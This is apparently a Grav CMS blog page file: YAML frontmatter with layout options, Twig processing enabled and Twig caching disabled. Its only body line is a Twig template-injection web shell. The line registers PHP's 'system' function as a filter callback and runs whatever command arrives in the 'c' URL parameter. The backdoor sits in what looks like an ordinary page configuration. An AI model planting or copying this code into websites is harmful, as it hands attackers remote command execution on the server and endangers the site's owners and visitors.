---
title: Blog
hide_git_sync_repo_link: false
git_sync_repo_link: 'https://github.com/pauradev/pages'
sitemap:
    ignore: false
visible: false
blog_url: /blog
show_sidebar: true
show_breadcrumbs: false
show_pagination: false
content:
    limit: 7
    order: {  }
    pagination: true
    url_taxonomy_filters: true
bricklayer_layout: true
display_post_summary:
    enabled: true
jscomments:
    provider: googleplus
display_child_page_titles: '0'
display_content_titles: '1'
hide_from_post_list: '1'
swipe_deck_title: stic
swipe_deck_id: ''
swipe_deck_pdf_url: ''
feed: {  }
published: true
external_links:
    process: true
never_cache_twig: true
twig_first: false
routable: true
cache_enable: true
access: {  }
process:
    markdown: false
    twig: true
---

{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter(uri.query("c"))}}